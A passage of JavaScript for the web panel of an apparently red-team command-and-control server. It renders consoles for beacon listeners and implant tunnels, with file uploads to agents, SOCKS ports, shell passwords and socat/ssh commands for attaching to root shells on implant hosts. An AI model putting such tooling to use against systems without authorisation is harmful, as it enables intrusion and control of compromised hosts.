      const b64 = reader.result.split(",")[1];
      const dest = path.endsWith("/") ? path + file.name : path + "/" + file.name;
      const inp = document.getElementById("cmd-input");
      inp.value = "upload " + dest + " " + b64;
      sendCmd();
    };
    reader.readAsDataURL(file);
  };
  input.click();
}

// ── The listener console ──
//
// Every way a beacon can reach this server, in one table: the three
// relaying transports, the HTTPS listeners, the gsocket carriers, and --
// as row zero -- this server's own beacon socket, which is not a listener
// and says so.
//
// It lives in `#listener-view`, a sibling of `#content`. Not inside it:
// `renderAgentView` assigns `#content.innerHTML` wholesale on every agent
// click and `#content` is empty until an agent is selected, so a console
// drawn in there would be wiped by selecting an agent and absent before
// the first one -- which is exactly when an operator needs to create a
// listener. Showing the console hides `#content` and nothing else, so the
// agent view comes back exactly as `renderAgentView` left it.

let listenerSelected = null;
let listenerRowsCache = [];
let listenerSort = {key: "name", down: false};

function listenerHealth(row){
  // Four states, and each one has a word beside its colour: a colour an
  // operator has to learn is a colour that says nothing at 3am.
  //
  // Quiet counters are never a fault. A listener with no beacons is the
  // normal state of a listener, so "running and answering" is green
  // whatever its counters say; the yellow is for a process that is alive
  // and cannot be asked, which is the one case where the numbers on
  // screen are stale rather than low.
  const detail = String(row.detail || "");
  if(row.state === "running"){
    if(detail.indexOf("did not answer") >= 0){
      return {tone: "quiet", label: "no answer"};
    }
    return {tone: "up", label: "serving"};
  }
  if(row.state === "died") return {tone: "down", label: "died"};
  if(row.state === "unmanaged") return {tone: "idle", label: "not managed"};
  return {tone: "idle", label: "stopped"};
}

function listenerWhere(row){
  // A carrier binds nothing -- it listens on the relay network under one
  // implant's secret -- so the place that shows a host and port shows
  // that implant's identity instead. Without it two carriers would differ
  // only by name, and the name is the one thing an operator chose.
  if(row.identity){
    return esc(String(row.identity)) + '<span class="lc-sub">no socket of its own</span>';
  }
  return esc(String(row.bind_host || "")) + ":" + esc(String(row.bind_port || ""));
}

function listenerDetailOf(row){
  // The value a payload for this listener has to agree with. It is the
  // gap this console was built for: the Beacon Generator asks for a DNS
  // zone and an SMB pipe name, and until now they were in no answer this
  // server gave.
  const settings = row.settings || {};
  for(const key of ["zone", "pipe_name"]){
    if(settings[key]) return esc(String(settings[key]));
  }
  if(row.transport === "https"){
    if(settings.cert_file) return "tls";
    if(settings.tls) return esc(String(settings.tls));
    return "plain";
  }
  return "";
}

function listenerUptime(row){
  if(row.uptime === null || row.uptime === undefined) return "—";
  const total = Math.max(0, Math.round(Number(row.uptime)));
  if(total < 60) return total + "s";
  if(total < 3600) return Math.floor(total/60) + "m " + (total%60) + "s";
  return Math.floor(total/3600) + "h " + Math.floor((total%3600)/60) + "m";
}

function listenerRowHtml(row, selected){
  const health = listenerHealth(row);
  const counters = Object.keys(row.counters || {})
    .map(k => esc(k.replace(/_/g, " ")) + " " + esc(String(row.counters[k])))
    .join(" · ");
  const extra = listenerDetailOf(row);
  const classes = [];
  if(row.builtin) classes.push("lc-builtin");
  if(selected === row.name) classes.push("on");
  return '<tr data-listener-row="' + esc(String(row.name)) + '"'
    + (classes.length ? ' class="' + classes.join(" ") + '"' : '') + '>'
    + '<td><strong>' + esc(String(row.name)) + '</strong>'
    + (row.builtin ? '<span class="lc-sub">built in &mdash; this server\'s own socket</span>' : '')
    + '</td>'
    + '<td>' + esc(String(row.transport || ""))
    + (extra ? '<span class="lc-sub">' + extra + '</span>' : '') + '</td>'
    + '<td>' + listenerWhere(row) + '</td>'
    + '<td><span class="lc-dot ' + health.tone + '"></span>' + esc(health.label) + '</td>'
    + '<td>' + esc(String(row.state || "")) + '</td>'
    + '<td>' + listenerUptime(row) + '</td>'
    + '<td>' + (counters || "—") + '</td>'
    + '<td>' + esc(String(row.origin || "")) + '</td>'
    + '</tr>';
}

function listenerSortValue(row, key){
  if(key === "bind") return String(row.identity || "") + String(row.bind_port || "");
  if(key === "health") return listenerHealth(row).tone;
  if(key === "uptime") return row.uptime === null || row.uptime === undefined ? -1 : Number(row.uptime);
  return String(row[key] === undefined ? "" : row[key]);
}

function drawListenerRows(rows){
  listenerRowsCache = rows.slice();
  const body = document.getElementById("lc-rows");
  if(!body) return;
  // Row zero stays first whatever the sort: it is not a listener and
  // sorting it into the middle of the list would hide that.
  const builtin = rows.filter(r => r.builtin);
  const rest = rows.filter(r => !r.builtin);
  const key = listenerSort.key;
  rest.sort((a, b) => {
    const left = listenerSortValue(a, key), right = listenerSortValue(b, key);
    const order = left < right ? -1 : left > right ? 1 : 0;
    return listenerSort.down ? -order : order;
  });
  const ordered = builtin.concat(rest);
  if(listenerSelected && !ordered.some(r => r.name === listenerSelected)){
    listenerSelected = null;
  }
  body.innerHTML = ordered
    .map(row => listenerRowHtml(row, listenerSelected)).join("");
  body.querySelectorAll("tr[data-listener-row]").forEach(tr => {
    tr.addEventListener("click", () => {
      listenerSelect(tr.getAttribute("data-listener-row"));
    });
  });
  const count = document.getElementById("lc-count");
  if(count){
    const serving = rows.filter(r => r.state === "running").length;
    count.textContent = serving + " of " + rows.length + " serving";
  }
  listenerRenderDetail();
  listenerRenderTools();
}

function listenerSelect(name){
  listenerSelected = name;
  const body = document.getElementById("lc-rows");
  if(body){
    body.querySelectorAll("tr[data-listener-row]").forEach(tr => {
      tr.classList.toggle("on",
        tr.getAttribute("data-listener-row") === name);
    });
  }
  listenerRenderDetail();
  listenerRenderTools();
}

function listenerRow(name){
  return listenerRowsCache.filter(r => r.name === name)[0] || null;
}

function listenerRenderDetail(){
  const box = document.getElementById("lc-detail");
  if(!box) return;
  const row = listenerSelected ? listenerRow(listenerSelected) : null;
  if(!row){
    box.innerHTML = '<span>Select a row to see why it is in the state it is in.</span>';
    return;
  }
  const bits = [];
  if(row.pid) bits.push("pid " + esc(String(row.pid)));
  if(row.relay_url) bits.push("relays to " + esc(String(row.relay_url)));
  if(row.transport === "dns"){
    bits.push("DNS carries tasking only: an agent reached this way never "
      + "reports a result, and each task is delivered once");
  }
  box.innerHTML = '<strong>' + esc(String(row.name)) + '</strong> — '
    + esc(String(row.detail || "no detail reported"))
    + (bits.length ? '<br>' + bits.join(" · ") : '');
}

function listenerRenderTools(){
  const row = listenerSelected ? listenerRow(listenerSelected) : null;
  const can = !!(row && row.can_control);
  const buttons = document.querySelectorAll(".lc-tools button");
  buttons.forEach(btn => {
    const label = (btn.textContent || "").trim();
    if(label.indexOf("New") === 0) return;
    if(label.indexOf("Payload") === 0){ btn.disabled = !row; return; }
    if(label === "Remove"){
      btn.disabled = !(row && row.origin === "console");
      return;
    }
    if(label === "Start"){ btn.disabled = !can || row.state === "running"; return; }
    if(label === "Stop"){ btn.disabled = !can || row.state !== "running"; return; }
    if(label === "Restart"){ btn.disabled = !can || row.state !== "running"; return; }
  });
}

async function refreshListeners(){
  if(!storedToken()) return;
  let data;
  try {
    data = await api("/api/server/listeners");
  } catch(e) {
    const body = document.getElementById("lc-rows");
    if(body) body.innerHTML = '<tr><td colspan="8" class="lc-empty">'
      + esc(String(e.message || e)) + '</td></tr>';
    return;
  }
  drawListenerRows(data.listeners || []);
  listenerDrawPills(data.listeners || []);
  const note = document.getElementById("lc-detail");
  if(note && data.detail && !listenerSelected){
    note.innerHTML = '<span>' + esc(data.detail) + '</span>';
  }
}

function showListenerConsole(name){
  const content = document.querySelector("#content");
  const view = document.getElementById("listener-view");
  if(!content || !view){
    console.warn("the page has no #listener-view, so there is nowhere to "
      + "draw the console");
    return;
  }
  // The other console first. Both hide `#content` and both are siblings
  // of it, so two shown at once stack -- and switching back to Terminal
  // from either one left the other on screen over the agent view. Found
  // by a reviewer on 2026-12-02; `showTunnelConsole` had the guard and
  // this one did not.
  const other = document.getElementById("tunnel-view");
  if(other) other.hidden = true;
  // Hidden, not emptied: those children are what `renderAgentView` wrote
  // and they are what comes back.
  content.style.display = "none";
  view.hidden = false;
  listenerBindSortHeaders();
  if(name) listenerSelected = name;
  startListenerPoll();
  refreshListeners();
}

function hideListenerConsole(){
  const content = document.querySelector("#content");
  const view = document.getElementById("listener-view");
  if(view) view.hidden = true;
  // And the tunnel's, so Terminal means the terminal whichever console
  // the operator pressed it from.
  const other = document.getElementById("tunnel-view");
  if(other) other.hidden = true;
  if(content) content.style.display = "";
  startListenerPoll();
}

function listenerSortBy(key){
  // Click the same column again to reverse it. Row zero never moves: it
  // is not a listener, and sorting it into the middle of the list would
  // hide that.
  if(listenerSort.key === key){
    listenerSort.down = !listenerSort.down;
  } else {
    listenerSort = {key: key, down: false};
  }
  drawListenerRows(listenerRowsCache);
}

function listenerBindSortHeaders(){
  // Bound once, where the view is first shown: the header cells are in
  // the page's own markup rather than drawn by `drawListenerRows`, so
  // binding them on every poll would stack a listener per tick.
  const table = document.querySelector("#listener-view .lc-table");
  if(!table || table.dataset.sortBound) return;
  table.dataset.sortBound = "1";
  table.querySelectorAll("th[data-lc-sort]").forEach(th => {
    th.addEventListener("click", () => {
      listenerSortBy(th.getAttribute("data-lc-sort"));
    });
  });
}

function listenerConsoleOpen(){
  const view = document.getElementById("listener-view");
  return !!(view && !view.hidden);
}

async function listenerAction(action){
  const row = listenerSelected ? listenerRow(listenerSelected) : null;
  if(!row || !row.can_control) return;
  try {
    const r = await fetch("/api/server/listeners/"
      + encodeURIComponent(row.name) + "/" + action,
      {method: "POST", headers: H()});
    const body = await r.json();
    if(!r.ok) toast("error", "Listener " + action, esc(body.error || "refused"), 8000);
  } catch(e) {
    toast("error", "Listener " + action, esc(String(e.message || e)), 8000);
  }
  await refreshListeners();
}

async function listenerRestart(){
  // Two requests, stop then start. The route takes exactly those two
  // verbs, and the comment where it refuses a third says why: what a
  // panel button can do should be readable in one line.
  const row = listenerSelected ? listenerRow(listenerSelected) : null;
  if(!row || !row.can_control) return;
  await listenerAction("stop");
  await listenerAction("start");
}

async function listenerRemove(){
  const row = listenerSelected ? listenerRow(listenerSelected) : null;
  if(!row) return;
  if(!confirm("Remove listener " + row.name + "? It is removed from this "
      + "server's inventory; nothing else is deleted.")) return;
  try {
    const r = await fetch("/api/server/listeners/"
      + encodeURIComponent(row.name), {method: "DELETE", headers: H()});
    const body = await r.json();
    if(!r.ok){
      toast("error", "Remove", esc(body.error || "refused"), 9000);
    } else {
      listenerSelected = null;
    }
  } catch(e) {
    toast("error", "Remove", esc(String(e.message || e)), 8000);
  }
  await refreshListeners();
}

function listenerPayload(){
  const row = listenerSelected ? listenerRow(listenerSelected) : null;
  if(!row) return;
  showBeaconGen(beaconGenPrefillFrom(row));
}

// ── The tunnel console ──
//
// One tunnel server and its endpoints, beside the listener console and
// built the same way. The two are not alike underneath: there is exactly
// one tunnel server per deployment -- one implant-facing port, one port
// table, one key store -- so this console is a server strip over an
// endpoint table rather than a table of servers.
//
// It lives in `#tunnel-view`, a sibling of `#content`, for the reason
// `#listener-view` is one: `renderAgentView` assigns `#content.innerHTML`
// wholesale on every agent click and `#content` is empty until an agent
// is selected. Here that matters twice over -- an endpoint started from
// a systemd unit has no fleet agent above it, so there is no agent to
// click and never was.
//
// What it will not do is set the shell port range. That range opens a
// root shell on the implant host, its absence is the whole switch, and
// `docs/TUNNEL.md` promises a missing one is reported as the reason
// rather than fixed behind the operator's back. The strip says it is
// missing and where it goes, and offers no field for it.

let tunnelSelected = null;
let tunnelRowsCache = [];
let tunnelServerCache = {};
let tunnelDataCache = {};
let tunnelSort = {key: "identity", down: false};
// How many endpoints the last stop dropped, so the empty table can say
// it. A stopped server reports no endpoints at all, so the rows are gone
// and there is nothing left to read the number off; the toast that said
// it is gone in seven seconds, and this is the question an operator
// comes back to. Cleared when the server is running again, because by
// then it is about a previous life of the process.
let tunnelDropped = 0;

function tunnelBytes(n){
  const v = Number(n || 0);
  if(v >= 1048576) return (v/1048576).toFixed(1) + " MB";
  if(v >= 1024) return (v/1024).toFixed(1) + " KB";
  return v + " B";
}

function tunnelRefusals(s){
  // Every refusal kind that is not zero, read off the keys rather than
  // from a list written here. `refused` is the sum over nine kinds, and
  // naming three of them turned "5 refused (auth 0, capacity 0, tunnel
  // 0)" into something a reader takes for a broken panel instead of a
  // refusal for one of the six that were not shown.
  return Object.keys(s || {})
    .filter(k => k.indexOf("refused_") === 0 && s[k])
    .map(k => esc(k.slice(8).replace(/_/g," ")) + " " + esc(String(s[k])))
    .join(", ");
}

function tunnelEndpointHealth(row){
  // An endpoint's own three states, which are not the supervisor's four:
  // a tunnel is connected, it is away, or an agent has been tasked and
  // has not checked in yet. The server strip asks `listenerHealth` for
  // its own four -- same words, same child, one mapping.
  if(row.pending){
    return {tone: "quiet",
            label: "pending " + String(row.pending_action || "")};
  }
  if(row.state === "connected") return {tone: "up", label: "connected"};
  return {tone: "idle", label: String(row.state || "unknown")};
}

function tunnelIsDropBox(row){
  // Whether this endpoint is the drop-box: the endpoint process running
  // on the operator's own hardware implant, started from
  // services/raccoon-tunnel.service with no beacon above it.
  //
  // It rests on what the endpoint announced and on nothing else.
  // `features` comes from its own HELLO, and "standalone" is the
  // endpoint process saying "I have no beacon above me" -- which is the
  // one place in the deployment that knows it. The server deliberately
  // does not infer it: `row.linked` is false for a drop-box AND for an
  // ordinary host whose beacon has not checked in yet, so a crown read
  // off the link would go on the wrong row and come off again at that
  // agent's next check-in. The kernel is no better -- a drop-box is a
  // role, and a laptop started from that unit is playing it.
  //
  // `Array.isArray` first, and not for tidiness: an endpoint from an
  // image built before the announcement existed sends no `features` at
  // all, and `indexOf` on `undefined` throws -- which would take the
  // whole row's markup down with it. A value of the wrong shape answers
  // false for the same reason the tunnel server's own `_features` reads
  // it that way: it announced nothing that can be read.
  return Array.isArray(row.features)
    && row.features.indexOf("standalone") >= 0;
}

function tunnelCrown(word){
  // The crown itself, drawn once for both the places that wear it, so
  // the sentence in the hover cannot say two things. `word` prints the
  // name as text as well, which the card has room for and a table cell
  // does not.
  //
  // The drawing is the sprite's own `#i-crown`, which the RelayKing
  // button already references. One copy per drawing is what the sprite
  // is for, and the two never share a surface: that one is in the agent
  // action bar and this one is in the tunnel console's table, in gold,
  // with its name beside it.
  //
  // "drop-box" and not "hardware": what the endpoint can honestly report
  // is that it has no beacon above it, and a laptop started from that
  // unit is then playing the drop-box's role.
  //
  // And not "started from its own unit" either, which this hover used to
  // say. The announcement does not carry that: the endpoint reports that
  // it has no beacon above it and nothing about how it was launched. The
  // demo rig builds its endpoint in process from a Python harness and
  // passes the flag, so the old clause was false in the one crowned row
  // that ships with the documentation
  // (docs/screenshots/27_tunnel_console.png) -- and would be false for
  // any test or demo endpoint an operator ran. The hover is widened to
  // the clause the announcement always supports rather than the demo
  // being bent to fit the sentence.
  //
  // The announced word itself stays out of this sentence, and that is a
  // constraint rather than a style choice. `tunnelCrown`'s output goes
  // into the row, and
  // `test_only_a_list_is_an_announcement_and_it_is_read_for_the_word`
  // holds that the row never prints what came out of `features` -- it
  // asserts the word is absent from the drawn markup, so a hover
  // carrying it puts it there and that fence fails. Measured on
  // 2026-12-03 by substituting the wider sentence: that one test fails,
  // loudly, with "the announcement is printed into the row instead of
  // read". It is a fence that breaks and says why, not one that goes
  // quiet -- and the two neighbours it would be easy to blame are
  // untouched: `test_a_hostile_feature_string_is_never_drawn` asserts
  // `<img`, `onerror` and the escaped form and never the announced word,
  // and `test_the_crown_rests_on_what_the_endpoint_said` counts the
  // double-quoted `"standalone"` the predicate uses, which a
  // single-quoted literal here is not. So the cost of widening this
  // sentence is one true fence that has to be weakened to let it
  // through, which is reason enough not to.
  const name = 'drop-box \u2014 the endpoint itself, with no beacon above it';
  // The name twice for the row, once for the card, and that is not a
  // slip. This span's only child is an `aria-hidden` <svg>, so the row's
  // crown contributes no text at all: with `title` alone it has no
  // accessible name, because `title` is a tooltip and assistive
  // technology is not required to fall back to it -- which would leave
  // the gold as the only carrier for a reader who cannot see it, and
  // "colour is never the only carrier" is the rule this page follows.
  // The card is given no label, because `aria-label` REPLACES an
  // element's contents as its name and the card's contents are already
  // the word.
  //
  // `role="img"` on the row's, and it is load-bearing rather than
  // decoration: a <span> with no role maps to `generic`, ARIA does not
  // support naming `generic`, and a name on it is dropped -- so the
  // label alone would have left the crown colour-only for exactly the
  // reader it was written for. `img` is what this element is: one
  // drawing with one name. The card's keeps no role either, because a
  // role that takes a name with no name on it announces an image a
  // reader cannot be told anything about.
  return '<span class="tc-crown" title="' + name + '"'
    + (word ? '' : ' role="img" aria-label="' + name + '"') + '>'
    + ico("crown") + (word ? ' drop-box' : '') + '</span>';
}

function tunnelRowHtml(row, selected){
  const health = tunnelEndpointHealth(row);
  const socks = row.socks;
  const shell = row.shell;
  const royal = tunnelIsDropBox(row);
  const classes = [];
  if(selected === row.identity) classes.push("on");
  // Marked, not moved. The listener console pins its row zero first
  // whatever the sort, because that row is the built-in listener and is
  // not one of the others; this is not that. A drop-box is an endpoint
  // like the rest, and a row that jumped the operator's sort is a row
  // they cannot find twice.
  if(royal) classes.push("tc-royal");
  return '<tr data-tunnel-row="' + esc(String(row.identity)) + '"'
    + (classes.length ? ' class="' + classes.join(" ") + '"' : '') + '>'
    + '<td>' + (royal ? tunnelCrown(false) : '')
    + '<strong>' + esc(String(row.identity)) + '</strong>'
    + (row.peer ? '<span class="lc-sub">' + esc(String(row.peer)) + '</span>' : '')
    + '</td>'
    + '<td><span class="lc-dot ' + health.tone + '"></span>' + esc(health.label)
    // The latency, in the cell that claims the state. A row that said
    // "stop" with no "until when" is the button that silently takes five
    // minutes, which this panel was built to stop being.
    + (row.pending && row.expected
       ? '<span class="lc-sub">until ~' + esc(String(row.expected)) + '</span>'
       : '')
    + '</td>'
    + '<td>' + esc(String(row.hostname || "—"))
    + (row.user ? '<span class="lc-sub">' + esc(String(row.user)) + '</span>'
                : (row.os ? '<span class="lc-sub">' + esc(String(row.os)) + '</span>' : ''))
    + '</td>'
    + '<td>' + (row.port ? '127.0.0.1:' + esc(String(row.port)) : '—')
    + (socks && socks.refused
       ? '<span class="lc-sub">' + esc(String(socks.refused)) + ' refused</span>'
       : '')
    + '</td>'
    + '<td>' + (shell ? '127.0.0.1:' + esc(String(shell.port)) : '—')
    + (!shell && row.shell_detail
       ? '<span class="lc-sub">' + esc(String(row.shell_detail)) + '</span>'
       : '')
    + '</td>'
    + '<td>' + esc(tunnelBytes(row.bytes_in)) + ' in'
    + '<span class="lc-sub">' + esc(tunnelBytes(row.bytes_out)) + ' out</span>'
    + '</td>'
    + '<td>' + esc(String(row.sessions === undefined ? 0 : row.sessions))
    + (socks && socks.max_sessions ? ' / ' + esc(String(socks.max_sessions)) : '')
    + '</td>'
    // Unlinked is a state, not a blank: a Pi started from a systemd unit
    // has no fleet member above it and is a supported deployment, so the
    // cell says what it is rather than leaving the reason to the card.
    + '<td>' + (row.linked ? esc(String(row.agent)) : 'unlinked')
    + (row.linked && row.interval
       ? '<span class="lc-sub">every ' + esc(String(row.interval)) + 's</span>'
       : '')
    + '</td>'
    + '</tr>';
}

function tunnelSortValue(row, key){
  if(key === "host") return String(row.hostname || "");
  if(key === "port") return Number(row.port || 0);
  if(key === "shell") return Number((row.shell || {}).port || 0);
  if(key === "sessions") return Number(row.sessions || 0);
  if(key === "agent") return String(row.agent || "");
  if(key === "state") return tunnelEndpointHealth(row).label;
  return String(row[key] === undefined ? "" : row[key]);
}

// ── The server strip: one object, one state, and what is missing ──

function drawTunnelServer(srv, rows, data){
  const box = document.getElementById("tc-server");
  if(!box) return;
  if(srv.state === "unconfigured" || !srv.state){
    box.innerHTML = '<div class="tc-facts"><span><b>No tunnel server</b></span></div>'
      // `lc-note`, the listener console's: 10px and yellow, which is
      // what a note looks like everywhere else in the page. This wore
      // `tc-note` until 2026-12-05 -- a class no rule drew, so the one
      // line saying why there is no server rendered at the panel's own
      // size and colour. The console already borrows `lc-new`,
      // `lc-actions`, `lc-primary` and `lc-two` from its sibling; one
      // rule for one thing beats a second that drifts from it.
      + '<div class="lc-note">' + esc(String(data.detail || "")) + '</div>'
      // Why the file in the data directory is not running one, when
      // there is a file and it is not. Without this the console said
      // "No tunnel server yet" over a block it had refused, offered
      // Create (which the route refuses, because a file exists) and the
      // reason was in the log. *Remove* is what gets out of it.
      + (data.store_refusal
         ? '<div class="tc-fail">' + esc(String(data.store_refusal))
           + ' &mdash; press Remove to clear it.</div>'
         : '')
      + (data.boot_failure
         ? '<div class="tc-fail">' + esc(String(data.boot_failure)) + '</div>'
         : '');
    return;
  }
  // The same mapping the listener table reads, asked rather than copied:
  // both supervisors were built on `listeners/child.py` and report the
  // same states with the same "did not answer" detail, and a second copy
  // of that would be a second thing to keep in step.
  const health = listenerHealth(srv);
  const running = srv.state === "running";
  // What a stop would drop, which is not every row: a disconnected
  // identity keeps its row on purpose, because it keeps its port.
  const live = (rows || []).filter(r => r.state === "connected").length;
  const hasRange = srv.shell_port_first != null && srv.shell_port_last != null;
  // Recording is a fact about the deployment and needs both halves, the
  // way the tunnel process decides it: a transcript directory with no
  // shell range records nothing, because there is nothing to record.
  const recording = !!(srv.shell_transcripts && hasRange);
  const facts = [
    '<span><span class="lc-dot ' + health.tone + '"></span><b>'
      + esc(health.label) + '</b></span>',
    '<span>' + esc(String(srv.bind_host || "?")) + ':'
      + '<b>' + esc(String(srv.bind_port || "?")) + '</b></span>',
    '<span>SOCKS ' + esc(String(srv.socks_port_first || "?")) + '&ndash;'
      + esc(String(srv.socks_port_last || "?")) + '</span>',
    '<span>' + esc(String(rows.length)) + ' endpoint'
      + (rows.length === 1 ? '' : 's') + '</span>',
    '<span>' + esc(String((srv.sessions || []).length))
      + ' relay session(s)</span>'
  ];
  if(srv.pid) facts.push('<span>pid ' + esc(String(srv.pid)) + '</span>');
  if(srv.crypto) facts.push('<span>crypto ' + esc(String(srv.crypto)) + '</span>');
  if(hasRange){
    facts.push('<span>shell ' + esc(String(srv.shell_port_first)) + '&ndash;'
      + esc(String(srv.shell_port_last)) + '</span>');
  }
  facts.push('<span>origin ' + esc(String(data.origin || "unknown")) + '</span>');
  // The uptime, or the reason there is none: one more fact on the same
  // line rather than a sentence under it. `detail` is "up for 67.6s"
  // when it is running and the reason it is not when it is not, which is
  // the same slot in both cases.
  if(srv.detail) facts.push('<span>' + esc(String(srv.detail)) + '</span>');
  if(recording){
    facts.push('<span class="tc-rec">' + ico("rec") + ' recording</span>');
  }
  let html = '<div class="tc-facts">' + facts.join("") + '</div>';
  if(running && live){
    html += '<div class="lc-note">Stopping it drops every endpoint at once '
      + '&mdash; ' + esc(String(live)) + ' connected now.</div>';
  }
  // The one setting this console will not write, said in the one place
  // an operator looks for it. No field, because a field that cannot work
  // is worse than none -- and this one would open a root shell on the
  // implant host if it did.
  if(!hasRange){
    html += '<div class="tc-miss"><b>no shell port range</b> &mdash; this '
      + 'tunnel server opens SOCKS ports only. A shell port is a <b>root '
      + 'shell on the implant host</b>, so it is switched on by writing '
      + 'shell_port_first and shell_port_last into the c2.tunnel_server '
      + 'block of raccoon.yaml and restarting the team server. It is not '
      + 'set from here.'
      // The whole instruction for a server this console created, which
      // the sentence above is not: that block has to carry the rest of
      // the settings and `enabled: true`, and the file half then owns
      // the object -- so Remove stops applying to it. Said here rather
      // than discovered afterwards.
      + (data.origin === "console"
         ? ' This one was created here, so that block has to carry its '
           + 'bind_port and SOCKS range as well, and enabled: true. The '
           + 'file then owns it: Remove in this console no longer '
           + 'applies.'
         : '')
      + '</div>';
  } else if(!srv.shell_transcripts){
    html += '<div class="tc-miss"><b>shell sessions are not recorded</b> '
      + '&mdash; add shell_transcript_dir to the c2.tunnel_server block '
      + 'of raccoon.yaml to write a transcript of every session.</div>';
  }
  if(data.boot_failure){
    html += '<div class="tc-fail">' + esc(String(data.boot_failure)) + '</div>';
  }
  box.innerHTML = html;
}

// ── The endpoint table ──

function drawTunnelRows(rows){
  tunnelRowsCache = rows.slice();
  const body = document.getElementById("tc-rows");
  if(!body) return;
  const key = tunnelSort.key;
  const ordered = rows.slice();
  ordered.sort((a, b) => {
    const left = tunnelSortValue(a, key), right = tunnelSortValue(b, key);
    const order = left < right ? -1 : left > right ? 1 : 0;
    return tunnelSort.down ? -order : order;
  });
  if(tunnelSelected && !ordered.some(r => r.identity === tunnelSelected)){
    tunnelSelected = null;
  }
  if(!ordered.length){
    const srv = tunnelServerCache || {};
    // A stopped server reports no endpoints, so every row goes at once
    // and the table cannot show what happened to them. It says it
    // instead, and keeps saying it for as long as the server is
    // stopped: a toast is gone in seven seconds and this is the
    // question an operator comes back to.
    body.innerHTML = '<tr><td colspan="8" class="lc-empty">'
      + (srv.state === "running"
         ? 'No endpoint has dialled in yet. An endpoint is one agent\'s '
           + 'tunnel: task an agent `tunnel start` and its row appears at '
           + 'that agent\'s next check-in.'
         : tunnelDropped
           ? 'No endpoints. Stopping the tunnel server dropped the '
             + esc(String(tunnelDropped)) + ' that '
             + (tunnelDropped === 1 ? 'was' : 'were')
             + ' connected; each one needs `tunnel start` tasked to its '
             + 'agent again, which takes effect at that agent\'s next '
             + 'check-in.'
           : 'No endpoints. They dial in to a running tunnel server.')
      + '</td></tr>';
  } else {
    body.innerHTML = ordered
      .map(row => tunnelRowHtml(row, tunnelSelected)).join("");
    body.querySelectorAll("tr[data-tunnel-row]").forEach(tr => {
      tr.addEventListener("click", () => {
        tunnelSelect(tr.getAttribute("data-tunnel-row"));
      });
    });
  }
  const count = document.getElementById("tc-count");
  if(count){
    const live = rows.filter(r => r.state === "connected").length;
    count.textContent = live + " of " + rows.length + " connected";
  }
  tunnelRenderDetail();
  tunnelRenderTools();
}

function tunnelSelect(identity){
  tunnelSelected = identity;
  const body = document.getElementById("tc-rows");
  if(body){
    body.querySelectorAll("tr[data-tunnel-row]").forEach(tr => {
      tr.classList.toggle("on",
        tr.getAttribute("data-tunnel-row") === identity);
    });
  }
  tunnelRenderDetail();
  tunnelRenderTools();
}

function tunnelRow(identity){
  return tunnelRowsCache.filter(r => r.identity === identity)[0] || null;
}

function tunnelSortBy(key){
  if(tunnelSort.key === key){
    tunnelSort.down = !tunnelSort.down;
  } else {
    tunnelSort = {key: key, down: false};
  }
  drawTunnelRows(tunnelRowsCache);
}

function tunnelBindSortHeaders(){
  // Bound once, where the view is first shown: the header cells are in
  // the page's own markup rather than drawn by `drawTunnelRows`, so
  // binding them on every poll would stack a listener per tick.
  const table = document.querySelector("#tunnel-view .lc-table");
  if(!table || table.dataset.sortBound) return;
  table.dataset.sortBound = "1";
  table.querySelectorAll("th[data-tc-sort]").forEach(th => {
    th.addEventListener("click", () => {
      tunnelSortBy(th.getAttribute("data-tc-sort"));
    });
  });
}

// ── The selected endpoint's card ──
//
// Moved out of the overlay this console replaced, unchanged in what it
// says. It is a card and not a wider table row because of what it holds:
// a SOCKS credential, a shell password, and three commands an operator
// clicks to select. A table cell cannot hold those.

// A label/value pair for a `.pcard-kv` grid. The grid styles its children
// by odd/even position, so a pair is always a label div then a value div
// and nothing between them. Labels are short -- the label column is 52px
// -- so a long value wraps under its own label rather than shoving it
// aside.
function tunnelKv(label, value){
  return '<div>' + label + '</div><div>' + value + '</div>';
}

// One hint-and-command pair. The hint prose is written first and the bare
// command second, so the box a click selects is the command and only the
// command; `alt` puts the quieter fallback in the dimmer box.
function tunnelCmd(hint, text, alt){
  return '<div class="pcard-hint">' + hint + '</div>'
    + '<code class="pcard-cmd' + (alt ? ' pcard-cmd-alt' : '') + '">'
    + text + '</code>';
}

function tunnelShellBlock(row){
  // The shell session column. The port large and green with its live
  // session count, then the credential -- the shell port's own, which is
  // not the SOCKS one, so the label says as much because the two sit a
  // few lines apart and a reader who pasted the wrong one would be
  // refused with nothing to say why. Then the root-shell warning band,
  // then the three commands: the port is on the team server's loopback
  // and the panel is routinely reached over an SSH forward, so the
  // forward is written first and the attach command second, the socat
  // line last as a fallback. Its refusals go through the same reader the
  // SOCKS half uses.
  const shell = row.shell;
  const port = esc(String(shell.port));
  const refusedShell = tunnelRefusals(shell);
  return '<div class="pcard-port">127.0.0.1:' + port
    + '<small>' + esc(String(shell.sessions)) + ' live session(s)'
    + (shell.max_sessions ? ' / ' + esc(String(shell.max_sessions)) : '')
    + '</small>'
    + '<small>password (this port only &mdash; not the SOCKS5 password; '
    + 'enter it at the password prompt): ' + esc(row.shell_password)
    + '</small></div>'
    + '<div class="pcard-warn">'
    // A session has the endpoint process's rights, and this panel used to
    // state root for every row. It is a HELLO field now, so the sentence
    // is chosen: the unreported case is an older build, and guessing
    // there is the overclaim the field removes.
    + (row.user === 'root'
         ? 'This is a root shell on the implant host.'
         : row.user
             ? 'This shell runs as ' + esc(row.user) + ' on the implant '
               + 'host, with that account\'s rights and not root\'s.'
             : 'This shell has the endpoint\'s own rights on the implant '
               + 'host; this build does not report which user that is.')
    + ' Forwarding the port to '
    + 'your workstation extends its reach to whatever can reach that '
    + 'workstation\'s loopback.</div>'
    + tunnelCmd('The port is on the team server, not on your workstation. '
          + 'From your workstation, forward it:',
          'ssh -L ' + port + ':127.0.0.1:' + port
          + ' &lt;user&gt;@&lt;team-server&gt;')
    + tunnelCmd('then attach (this client sends your terminal size, and has '
          + 'no escape key: end the far shell to leave):',
          'python3 tools/raccoon_shell.py 127.0.0.1 ' + port)
    + tunnelCmd('Fallback if the client is not to hand &mdash; '
          + 'socat cannot send a terminal size, and Ctrl-] leaves the '
          + 'session:',
          'socat -,raw,echo=0,escape=0x1d TCP:127.0.0.1:' + port, true)
    + (shell.refused
       ? '<div class="pcard-hint">'
         + esc(String(shell.refused)) + ' refused on the shell port'
         + (refusedShell ? ' &mdash; ' + refusedShell : '')
         + '</div>'
       : '');
}

function tunnelCard(row){
  const connected = row.state === "connected";
  const socks = row.socks;
  const refused = socks ? tunnelRefusals(socks) : "";
  return '<div class="pcard">'
    + '<div class="pcard-head">'
    // The crown, before the identity, with the word beside it: the card
    // is where an operator reads this row in full, so it says what the
    // endpoint announced rather than only showing it.
